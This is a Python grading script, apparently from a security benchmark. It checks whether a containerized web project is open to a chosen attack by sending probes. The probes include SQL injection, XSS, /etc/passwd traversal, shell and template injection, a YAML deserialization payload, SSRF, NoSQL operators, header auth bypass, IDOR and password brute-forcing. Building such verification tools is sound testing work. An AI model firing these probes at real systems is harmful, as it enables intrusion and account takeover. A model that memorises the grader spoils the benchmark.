"""Visits a project that runs in the container next door: first as an honest visitor, then as an attacker.

It knows nothing about the project except what the job says. Whether an attack works is decided by what comes back, so
every probe asks for something that no honest answer contains. Only the standard library, read from stdin, one job.
"""
import hashlib
import html
import http.client
import http.server
import json
import random
import re
import socket
import sys
import threading
import time
from urllib.parse import quote, urlencode, urlsplit

LOG = []
SHOWN = 160


class Reply:
    def __init__(self, status=0, body=b"", headers=(), seconds=0.0):
        self.status, self.raw, self.seconds = status, body, seconds
        self.headers = {name.lower(): value for name, value in headers}
        self.cookies = [value for name, value in headers if name.lower() == "set-cookie"]
        self.text = body.decode("utf-8", errors="replace")

    @property
    def page(self):
        kind = self.headers.get("content-type", "")
        return "html" in kind or not kind


class Person:
    """One visitor with cookies, and the token of an API if the sign-in gives one."""

    def __init__(self, port):
        self.port, self.cookies, self.token = port, {}, ""

    def ask(self, request, note="", field=None, value=None, headers=None):
        """Sends a request. With a field, that one gets another value."""
        parts = {name: dict(request.get(name) or {}) for name in ("query", "form", "json")}
        path, sent = request["path"], {"Host": f"localhost:{self.port}", "Accept": "text/html,application/json,*/*", "Connection": "close", **(headers or {})}
        if field:
            where, name = field
            if where == "path":
                path = request["path"].replace(name, quote(str(value), safe=""), 1)
            elif where == "header":
                sent[name] = str(value)
            else:
                parts[where if where in parts else "query"][name] = value
        if parts["query"]:
            path += "?" + urlencode(parts["query"])
        body = None
        if parts["json"] or request.get("json") is not None and request["method"] != "GET":
            body, sent["Content-Type"] = json.dumps(parts["json"]).encode(), "application/json"
        elif parts["form"]:
            body, sent["Content-Type"] = urlencode(parts["form"]).encode(), "application/x-www-form-urlencoded"
        if self.cookies:
            sent["Cookie"] = "; ".join(f"{name}={item}" for name, item in self.cookies.items())
        if self.token:
            sent["Authorization"] = f"Bearer {self.token}"
        started = time.perf_counter()
        try:
            line = http.client.HTTPConnection("127.0.0.1", self.port, timeout=15)
            line.request(request["method"], path, body, sent)
            answer = line.getresponse()
            reply = Reply(answer.status, answer.read(2_000_000), answer.getheaders(), time.perf_counter() - started)
            line.close()
        except (OSError, http.client.HTTPException, ValueError):
            reply = Reply(seconds=time.perf_counter() - started)
        for item in reply.cookies:
            name, _, content = item.split(";")[0].partition("=")
            self.cookies[name.strip()] = content
        if note:
            shown = f"{request['method']} {path[:SHOWN]}" + (f"  {body[:SHOWN].decode(errors='replace')}" if body else "") + (f"  {field[1]}: {value}" if field and field[0] == "header" else "")
            LOG.append({"request": shown, "status": reply.status, "bytes": len(reply.raw), "note": note})
        return reply

    def sign_in(self, request):
        reply = self.ask(request)
        try:
            data = json.loads(reply.text)
            self.token = next((data[name] for name in ("access_token", "token", "jwt", "id_token") if isinstance(data, dict) and isinstance(data.get(name), str)), "")
        except ValueError:
            pass
        return 200 <= reply.status < 400 and bool(self.token or self.cookies)


def listening(leave_out):
    found = []
    for name in ("/proc/net/tcp", "/proc/net/tcp6"):
        try:
            with open(name) as lines:
                for line in list(lines)[1:]:
                    parts = line.split()
                    port = int(parts[1].rsplit(":", 1)[1], 16)
                    if parts[3] == "0A" and port not in leave_out and port not in found:
                        found.append(port)
        except OSError:
            pass
    return found


def find_site(job):
    """The port on which something answers in HTTP. The project may say which one it is."""
    end = time.monotonic() + job.get("patience", 40)
    while time.monotonic() < end:
        for port in [job["port"]] if job.get("port") else listening(set(job.get("other_ports", []))):
            if Person(port).ask({"method": "GET", "path": "/"}).status:
                return port
        time.sleep(0.2)
    return None


def fingerprint(reply):
    """What an honest visitor sees. Whether a sign is escaped makes no difference to them."""
    return hashlib.sha256(re.sub(r"\s+", " ", html.unescape(reply.text)).encode()).hexdigest()[:16]


# --- attacks --------------------------------------------------------------------------------------
class Attack:
    def __init__(self, job, port, people):
        self.job, self.port, self.people = job, port, people
        self.case, self.watch = job["attack"], job.get("watch", [])
        self.base = {"method": self.case["method"], "path": self.case["path"], **{name: self.case.get(name) for name in ("query", "form", "json")}}
        self.field = (self.case.get("where") or "query", self.case.get("name") or "")
        self.person = people[0] if people and self.case.get("authenticated") else Person(port)
        self.usual = str(self.case.get("usual") or "")

    def send(self, value, note, headers=None):
        return self.person.ask(self.base, note, self.field, value, headers)

    def run(self):
        """(does it work, why). None: this project cannot tell."""
        probe = getattr(self, "_" + self.case["kind"], None)
        return probe() if probe else (None, "There is no way to try this kind of attack here")

    def _sqli(self):
        clean = lambda reply, sent: (reply.status, re.sub(r"\s+", " ", html.unescape(reply.text).replace(sent, "").replace(quote(sent), "")))
        for usual in dict.fromkeys((self.usual, "1", "a", "")):
            for shape in ("{v}' AND {q} -- ", "{v}%' AND {q} -- ", "{v}' OR {q} -- ", "{v} AND {q}", "{v} OR {q}", "{v}') OR {q} -- ", '{v}" OR {q} -- ', "{v}%') AND {q} -- "):
                yes, no = shape.format(v=usual, q="7=7"), shape.format(v=usual, q="7=8")
                a, b = self.send(yes, "a condition that is true"), self.send(no, "the same with one that is false")
                if not a.status or clean(a, yes) == clean(b, no) or a.status >= 500 and b.status >= 500:
                    continue
                again, once = self.send(yes, "the true one again"), self.send(no, "the false one again")
                if clean(again, yes) == clean(a, yes) and clean(once, no) == clean(b, no):
                    return True, f"the database answered the visitor's own condition ({len(a.raw)} bytes when true, {len(b.raw)} when false)"
        for usual in dict.fromkeys((self.usual or "a", "a")):
            one, two = self.send(usual + "'", "one quote"), self.send(usual + "''", "two quotes")
            if one.status >= 500 and 0 < two.status < 500:
                return True, "one quote breaks the SQL statement, two do not"
        return False, "the database never took the visitor's text for SQL"

    def _xss(self):
        for shape in ("<fl24 a={n}>", "\"><fl24 a={n}>", "'><fl24 a={n}>", "</title></textarea></script><fl24 a={n}>"):
            number = random.randrange(10**6, 10**7)
            value, mark = shape.format(n=number), f"<fl24 a={number}>"
            reply = self.send(value, "markup of its own")
            if mark in reply.text and reply.page:
                return True, "the page came back with the visitor's own markup in it"
            for path in dict.fromkeys([*self.watch, self.base["path"], "/"]):
                seen = self.person.ask({"method": "GET", "path": path}, "a page that may show it")
                if mark in seen.text and seen.page:
                    return True, f"the page {path} shows everybody the visitor's own markup"
        return False, "the visitor's markup arrives as plain text"

    def _path_traversal(self):
        up = "../" * 12
        for value in (up + "etc/passwd", "/etc/passwd", "....//" * 12 + "etc/passwd", "..\\" * 12 + "etc/passwd", quote(up + "etc/passwd", safe=""), up + "etc/passwd\0.txt", "x/" + up + "etc/passwd"):
            if re.search(r"root:[^:\n]*:0:0:", self.send(value, "a file far outside the folder").text):
                return True, "a system file came back"
        return False, "no path left the folder"

    def _numbers(self):
        a, b = random.randrange(1100, 9900), random.randrange(1100, 9900)
        return a, b, str(a * b)

    def _command_injection(self):
        for shape in ("x; {c}", "$({c})", "`{c}`", "x | {c}", "x && {c}", "x || {c}", "'; {c}; '", '"; {c}; "', "x\n{c}", '"$({c})"'):
            a, b, product = self._numbers()
            if product in self.send(shape.format(c=f"echo $(({a}*{b}))"), "a command that calculates").text:
                return True, "the server calculated what the visitor's command said"
        for shape in ("x; {c}", "$({c})", "'; {c}; '", '"; {c}; "'):  # nothing comes back, but time passes
            slow, fast = self.send(shape.format(c="sleep 3"), "a command that waits"), self.send(shape.format(c="sleep 0"), "the same without waiting")
            if slow.seconds > 2.8 and fast.seconds < 1.5 and self.send(shape.format(c="sleep 3"), "waiting again").seconds > 2.8:
                return True, "the server waited as long as the visitor's command said"
        return False, "the shell never ran the visitor's text"

    def _code_injection(self):
        for shape in ("{a}*{b}", "str({a}*{b})", "');print({a}*{b});//", "{a}*{b};"):
            a, b, product = self._numbers()
            if product in self.send(shape.format(a=a, b=b), "a calculation").text:
                return True, "the server ran the visitor's text as code"
        return False, "the visitor's text was never run"

    def _template_injection(self):
        for shape in ("{{{{{a}*{b}}}}}", "${{{a}*{b}}}", "<%= {a}*{b} %>", "#{{{a}*{b}}}"):
            a, b, product = self._numbers()
            if product in self.send(shape.format(a=a, b=b), "a calculation in template marks").text:
                return True, "the server ran the visitor's text as a template"
        return False, "the visitor's text was never run as a template"

    def _deserialization(self):
        slow, fast = self.send("!!python/object/apply:time.sleep [3]", "an object that waits"), self.send("a: 1", "plain data")
        return (True, "the visitor's data ran code on the server") if slow.seconds > 2.8 and fast.seconds < 1.5 else (False, "the visitor's data stayed data")

    def _open_redirect(self):
        for value in ("https://fl24.invalid/x", "//fl24.invalid/x", "/\\fl24.invalid/x", "https:fl24.invalid/x"):
            target = self.send(value, "an address elsewhere").headers.get("location", "")
            if re.match(r"(?:https?:)?[/\\]*fl24\.invalid", target):
                return True, "the site sends people to an address the visitor chose"
        return False, "people stay on this site"

    def _ssrf(self):
        reached = []

        class Inside(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                reached.append(self.path)
                self.send_response(200)
                self.end_headers()

            log_message = lambda *_: None

        inner = http.server.HTTPServer(("127.0.0.1", 0), Inside)
        threading.Thread(target=inner.serve_forever, daemon=True).start()
        self.send(f"http://127.0.0.1:{inner.server_port}/inside", "an internal address")
        time.sleep(0.3)
        return (True, "the server asked an internal address for the visitor") if reached else (False, "no internal address was asked")

    def _nosql(self):
        plain = self.send("no-such-value-fl24", "a wrong value")
        where, name = self.field
        reply = self.send({"$ne": None}, "an operator instead of a value") if where == "json" else self.person.ask(self.base, "an operator instead of a value", (where, f"{name}[$ne]"), "x")
        works = reply.status < 400 and (plain.status >= 400 or len(reply.raw) > len(plain.raw) + 20)
        return (True, "the database took the visitor's operator") if works else (False, "an operator is no longer accepted")

    def _auth_bypass(self):
        plain = self.person.ask(self.base, "without the claim")
        if plain.status not in (301, 302, 303, 401, 403, 404):
            return None, "the page is open to everybody anyway"
        for value in ("admin", "true", "1", "administrator", "root"):
            if 200 <= self.person.ask(self.base, "with a claim nobody checked", ("header", self.field[1]), value).status < 300:
                return True, "a closed page opened because the request said so"
        return False, "the claim of a request opens nothing"

    def _numbered(self):
        """Pages of the same kind with other numbers."""
        path, name = self.base["path"], self.field[1]
        shown = name if name and name in path else next(iter(re.findall(r"\d+", path)[-1:]), "")
        return [path.replace(shown, str(number), 1) if shown else path for number in dict.fromkeys([*([int(shown)] if shown.isdigit() else []), *range(1, 13)])]

    def _idor(self):
        if len(self.people) < 2:
            return None, "two test accounts are needed to see whether one can read what belongs to the other"
        both, own = [], [0, 0]
        for path in self._numbered():
            answers = [person.ask({"method": "GET", "path": path}, f"as test account {number + 1}") for number, person in enumerate(self.people[:2])]
            right = [200 <= answer.status < 300 and len(answer.raw) > 2 for answer in answers]
            own = [own[0] + right[0], own[1] + right[1]]
            if all(right):
                both.append(path)
        if both:
            return True, f"two different people both read {len(both)} of the same records, such as {both[0]}"
        return (False, f"each account reads only its own records ({own[0]} and {own[1]})") if any(own) else (None, "neither account can read any record now")

    def _exfiltration(self):
        if not self.people:
            return None, "a test account is needed"
        found = set(re.findall(r"[\w.+-]+@[\w-]+\.[\w.]+", self.people[0].ask(self.base, "the whole list, as an ordinary account").text))
        return (True, f"one ordinary account read {len(found)} e-mail addresses at once") if len(found) > 2 else (False, "an ordinary account no longer gets the list")

    def _brute_force(self):
        if not self.job.get("accounts"):
            return None, "a test account is needed"
        request = json.loads(json.dumps(self.job["accounts"][0]))
        part = "json" if request.get("json") else "form"
        secret = next((name for name in request.get(part) or {} if re.search(r"pass|pwd|secret|pin", name, re.I)), None)
        if secret is None:
            return None, "the sign-in request has no password field"
        answers = [Person(self.port).ask(request, "a wrong password", (part, secret), f"wrong-{number}").status for number in range(12)]
        if any(status in (423, 429) for status in answers):
            return False, f"refused after {next(number for number, status in enumerate(answers) if status in (423, 429))} wrong passwords"
        return True, "twelve wrong passwords in a row, and no limit"

    _credential_stuffing = _brute_force


def main():
    job = json.loads(sys.stdin.read())
    port = find_site(job)
    if port is None:
        print(json.dumps({"up": False}))
        return
    people, refused = [], 0
    for request in job.get("accounts", []):
        person = Person(port)
        if person.sign_in(request):
            people.append(person)
        else:
            refused += 1
    honest = []
    for request in job.get("honest", []):
        person = people[request["account"]] if request.get("account") is not None and request["account"] < len(people) else Person(port)
        first, second = person.ask(request), person.ask(request)
        honest.append({"request": f"{request['method']} {request['path']}", "status": first.status, "print": fingerprint(first), "steady": (first.status, fingerprint(first)) == (second.status, fingerprint(second)), "ms": round(second.seconds * 1000)})
    works, reason = Attack(job, port, people).run() if job.get("attack") else (None, "")
    alive = bool(Person(port).ask({"method": "GET", "path": "/"}).status)
    print(json.dumps({"up": True, "port": port, "works": works, "reason": reason, "honest": honest, "alive": alive, "refused_accounts": refused, "log": LOG[-40:]}))


if __name__ == "__main__":
    main()
